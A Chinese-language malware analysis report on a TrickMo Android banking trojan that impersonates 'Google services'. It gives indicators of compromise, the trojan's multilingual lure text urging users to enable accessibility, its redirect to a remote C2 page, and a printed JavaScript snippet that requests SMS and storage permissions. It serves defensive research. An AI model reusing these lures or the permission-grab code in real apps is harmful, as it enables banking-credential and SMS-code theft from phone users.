# [sample] TrickMo 假冒 Google services 并以 JS 桥与 Native 解密对抗的银行木马样本分析（17fc5d1c）

* **攻击类型**：Android 移动银行木马与覆盖层凭据窃取（`Google services` 与 `Google Play services` 双重身份冒用 · 本地多语言 HTML 分步引导开启无障碍 · ZIP 加密标志伪装与 Native SO 字符串解密 · `smartclickhub[.]eu` 远端接管）
* **活跃时间与地区**：2025 年捕获（MalwareBazaar 2022–2026 样本池 · 内置英文、西班牙语、法语、德语多国引导文案）
* **涉事软件与样本**：
  * **伪装应用与宣称品牌**：桌面名与系统无障碍列表名均为 `Google services`（复用同一字符串资源 `@7F0E001C`），本地 HTML 引导页第 3 步宣称服务对象为 `Google Play services`
  * **恶意家族**：`TrickMo`
  * **包名**：`centtem.houe948.ov`
  * **关键组件**：Application 类 `com.hazard.fence.Ismartround`；混淆类 `Jventuredrastic`；无障碍服务 `centtem.houe948.ov.JJLg9J3H9dOTlJFkNh`；随机命名隐藏壳 Activity（`FYbtu4nN`、`vwNxNJYASd`、`ojfY0f4MWzO`、`dyjGgnh`、`dnCongKR186`、`ConstraintProxy$Batter` 等）；Native 解密库 `libs/libcrashyltics.so`（导出 `Java_androidx_appcompat_widget_ZoeUtils_decodeStringNative`）；密文载荷 `assets/aHsPU.json`（`5.1 MB`）
  * **C2 与远端控制页**：`https://smartclickhub.eu/error/`
  * **高危权限**：`CALL_PHONE`、`CAMERA`、`PACKAGE_USAGE_STATS`、`PROCESS_OUTGOING_CALLS`、`QUERY_ALL_PACKAGES`、`READ_CONTACTS`、`READ_SMS`、`RECEIVE_SMS`、`RECORD_AUDIO`、`REQUEST_IGNORE_BATTERY_OPTIMIZATIONS`、`REQUEST_INSTALL_PACKAGES`、`SEND_SMS`、`SYSTEM_ALERT_WINDOW`、`WRITE_SETTINGS`、`BIND_ACCESSIBILITY_SERVICE`
  * **样本 SHA-256**：`17fc5d1c8bd8b10471131282e42ec289bb1e1ee107ca676f369bb42fc3643af3`（APK 体积 `6,865,208` 字节）
  * **样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_17fc5d1c8b8b104.apk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：冷启动密文初始化与本地多语言教学页渲染

* **行为序列与强迫交互**：
  1. 样本启动后由 `Application` 类 `com.hazard.fence.Ismartround` 的 `attachBaseContext` / `onCreate` 加载 `5.1 MB` 高熵密文 `assets/aHsPU.json`，并经 `libs/libcrashyltics.so` 解密核心逻辑（真实入口 Activity 隐藏在加密 DEX 内）。
  2. 宿主内嵌 WebView 加载 `239 KB` 的本地 `assets/www/index.html`；`DOMContentLoaded` 首先调用 JS 桥 `android.startPushService()` 启动后台保活/推送服务，再检测 `android.isAccessibilityServiceEnabled()`。
  3. 确认无障碍尚未开启后，页面隐藏加载指示器并渲染 `id="main-content"` 的三步无障碍引导教学（`foAccess`、`step_1`、`step_2`、`step_3`），内置 `en`、`es`、`fr`、`de` 多语言切换及 Xiaomi（`Downloaded apps`）/ Samsung（`Installed apps`）菜单适配，底部仅放置单一绿色按钮 `#btn1`（无取消或跳过控件）。
* **真实诱骗原话 / 界面文案**：

> **【本地 WebView 英文分步引导文案（`assets/www/index.html` default 分支）】**
> * `"Activate Accessibility services for the correct application work."`（请启用无障碍服务，以便应用正常工作。）
> * `"Step 1. - Go to Settings"`（第 1 步：进入设置。）
> * `"Step 2. - Open \"Downloaded Services\""`（第 2 步：打开「已下载的服务」。Xiaomi 分支为 `"Step 2. - Open \"Downloaded apps\""`，Samsung 分支为 `"Step 2. - Open \"Installed apps\""`）
> * `"Step 3. - Activate services for the Google Play services"`（第 3 步：为 Google Play services 启用服务。）
> * `"Go to Settings"`（前往设置——绿色按钮 `#btn1` 文案）
>
> **【同源西班牙语 / 法语 / 德语引导文案（`assets/www/index.html` switch 分支）】**
> * 西班牙语：`"Activar los servicios de accesibilidad para el correcto funcionamiento de la aplicación. / Paso 1. - Ve a Configuración / Paso 2. - Abra el menú \"Servicios descargados\" / Paso 3. - Activar servicios para Google services / Aceptar y continuar"`（为让应用正常运行，请启用无障碍服务。第 1 步：进入设置；第 2 步：打开「已下载的服务」菜单；第 3 步：为 Google services 启用服务。按钮：接受并继续。）
> * 法语：`"Activez les services d'accessibilité pour les travaux d'application corrects. / Étape 1. - Accédez aux paramètres / Étape 2. - Ouvrez le menu \"Services téléchargés\" / Étape 3. - Activer les services pour Google Play services / Aller aux paramètres"`（请启用无障碍服务以保证应用正常工作。第 1 步：进入设置；第 2 步：打开「已下载的服务」菜单；第 3 步：为 Google Play services 启用服务。按钮：前往设置。）
> * 德语：`"Aktivieren Sie Barrierefreiberdienste für die richtige Anwendungsarbeit. / Schritt 1. - Gehen Sie zu Einstellungen / Schritt 2. - Öffnen Sie das Menü \"Installierte Apps\" / Schritt 3. - Aktivieren Sie die Dienste für den Google services / Gehe zu den Einstellungen"`（请启用无障碍服务以保证应用正常工作。第 1 步：进入设置；第 2 步：打开「已安装的应用」菜单；第 3 步：为 Google services 启用服务。按钮：前往设置。）

#### 阶段 2：JS 桥一键跳系统无障碍与同源品牌混淆

* **行为序列与强迫交互**：
  1. 用户点击引导页底部按钮 `#btn1` 后，触发 `onclick="android.openAccessibilitySettings(true)"`，由原生 JS 桥直接跳转至系统无障碍设置页 `android.settings.ACCESSIBILITY_SETTINGS`。
  2. 在系统「已下载的服务」列表中，服务 `centtem.houe948.ov.JJLg9J3H9dOTlJFkNh` 的 `android:label` 复用与桌面名相同的 `@7F0E001C`（显示为 `Google services`），而 `android:description` 为空，使受害者在列表页无法看到任何用途说明，同时与引导页中宣称的 `Google Play services` 形成错配混用。
  3. 每次页面重建或从设置页返回均会再次执行 `DOMContentLoaded` 判定并继续停留引导页；`assets/www/inject.js` 同时通过 `android.setVar("ACB_Cancel","go")` 向宿主下发返回/取消控制变量。
  4. 在真机 UTG 自动遍历中，从桌面抽屉未能查找到 `Google services` 入口后，探针静态切入混淆 Activity `ojfY0f4MWzO` → `dyjGgnh` → `dnCongKR186` → `ConstraintProxy$Batter`，均呈现无文本空白页，展现出反自动化沙箱特征。
* **真实诱骗原话 / 界面文案**：

> **【系统无障碍列表项与预置 Google 组件描述素材（`resources.arsc`）】**
> * 系统无障碍服务条目名称：`"Google services"`（`android:description` 为空）
> * 包内预置字符串：`"This component provides core functionality like authentication to your Google services, synchronized contacts, access to all the latest user"`（该组件为你的 Google 服务提供身份验证、联系人同步、访问最新用户数据等核心功能。）

![阶段 2 实景（本机实拍）：TrickMo（17fc5d1c8bd8）真机 8 帧 UTG 序列，展示桌面抽屉未发现入口后静态进入包内空白混淆 Activity ojfY0f4MWzO→dyjGgnh→dnCongKR186→ConstraintProxy$Batter 的实测画面](../../../../assets/samples/android/17fc5d1c8bd8_utg_storyboard.png)

#### 阶段 3：跳转远端错误页并批量索取短信、存储与保活权限

* **行为序列与强迫交互**：
  1. 一旦用户拨开无障碍开关，`android.isAccessibilityServiceEnabled()` 返回 `true`，WebView 即刻执行 `window.location.href = "https://smartclickhub.eu/error/"` 转向远端二阶段页面。
  2. 页面加载后，`assets/www/inject.js` 检测 URL 命中 `error`，立即在 `DOMContentLoaded` 阶段调用 `android.requestPermissions(...)` 连续索取外部存储读写（`WRITE_EXTERNAL_STORAGE`、`READ_EXTERNAL_STORAGE`）、短信读取/接收（`READ_SMS`、`RECEIVE_SMS`）和电话状态（`READ_PHONE_STATE`）权限。
  3. 同时脚本在页面加载后第 5 秒与第 10 秒两次调用 `android.requestIgnoreBatteryOptimizations()` 诱导用户放行后台白名单保活。
* **真实诱骗原话 / 界面文案**：原文未披露远端 `https://smartclickhub.eu/error/` 运行期下发页面的具体文案（内容静态不可见）。

#### 阶段 4：全能力无障碍接管与银行凭据/卡密覆盖层窃取

* **行为序列与强迫交互**：
  1. 样本在 `res/xml/accessibilityservice.xml` 中申请了 `canRetrieveWindowContent`、`canPerformGestures`、`canRequestFilterKeyEvents`、`canTakeScreenshot` 与 `canRequestFingerprintGestures` 等全量无障碍能力，并结合 Manifest 声明的 `SYSTEM_ALERT_WINDOW` 悬浮窗权限，可在网银或支付应用切换至前台时压栈覆盖层采集登录凭据与银行卡信息。
  2. 配合已获取的 `READ_SMS`/`RECEIVE_SMS` 权限截获短信验证码，同步回传至远端控制服务器完成盗刷。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 样本静态载荷未固化具体银行表单文案（二阶段由 `https://smartclickhub.eu/error/` 与加密载荷 `assets/aHsPU.json` 运行期下发），机制上通过全屏 WebView 覆盖层在网银/支付应用前台压栈索取账户口令与银行卡卡号/CVV 信息。

![阶段 4 实景（机制参照 · 同序列银行卡信息覆盖层）：展示移动网银木马在获权后弹出的通用全屏银行卡号核验表单（标题 Enter card details，含主流卡组织标识、Card number 输入框与蓝色 Continue 按钮）](../../../../assets/samples/android/51f9c37c3eec_apk_webview_overlay.png)

---

### 真实样本静态逆向与代码对抗特征

* **ZIP 目录加密标记伪装与 Native 字符串解密**：
  * `classes.dex`（仅 `37 KB`，暴露 `com.hazard.fence.Ismartround` 与 `Jventuredrastic` 两个混淆类）与全部 `assets/*` 条目在 ZIP 中央目录中被刻意置上加密标志，直接阻碍常规静态解包工具读取；
  * `assets/aHsPU.json`（`5.1 MB`）为高熵密文，运行时通过 `libs/libcrashyltics.so` 导出的 `Java_androidx_appcompat_widget_ZoeUtils_decode*Native` 函数解密还原实际载荷与反撤权逻辑。
* **全能力无障碍配置与隐藏壳 Activity**：
  * Manifest 声明了多个配置 `excludeFromRecents` 与 `noHistory` 的随机大小写命名 Activity（`FYbtu4nN`、`vwNxNJYASd` 等）隐藏任务栈痕迹；
  * `res/xml/accessibilityservice.xml` 声明 `isAccessibilityTool` 属性并开启 `canRetrieveWindowContent`、`canPerformGestures`、`canRequestFilterKeyEvents`、`canTakeScreenshot` 与 `canRequestFingerprintGestures`。
* **关键桥接与二阶段脚本锚点**：
  * `assets/www/index.html`：`var app_title = 'Google services'`、`onclick="android.openAccessibilitySettings(true)"`、`isAccessibilityServiceEnabled()` 判定跳转 `https://smartclickhub.eu/error/`；
  * `assets/www/inject.js`：检测 URL `includes("error")` 后调用：
    ```javascript
    android.requestPermissions([
      'android.permission.WRITE_EXTERNAL_STORAGE',
      'android.permission.READ_EXTERNAL_STORAGE',
      'android.permission.READ_SMS',
      'android.permission.RECEIVE_SMS',
      'android.permission.READ_PHONE_STATE'
    ]);
    android.requestIgnoreBatteryOptimizations();
    ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：暂无独立公开网页分析报告（本档案基于本地样本二进制静态逆向与真机 UTG 实测构建，样本来源池：`MalwareBazaar_2022_2026`）。
* **真实下载样本**：
  * **SHA-256**：`17fc5d1c8bd8b10471131282e42ec289bb1e1ee107ca676f369bb42fc3643af3`
  * **样本总库归档路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_17fc5d1c8b8b104.apk`
  * **本地磁盘样本与 UTG 实测目录**：[TrickMo__17fc5d1c8b.apk](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/android/样本库/恶意样本/TrickMo__17fc5d1c8b.apk) · [TrickMo__17fc5d1c8b](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/调研结果/01_实测应用分析/恶意应用/02_跑通有UTG但未触发无障碍/TrickMo__17fc5d1c8b)
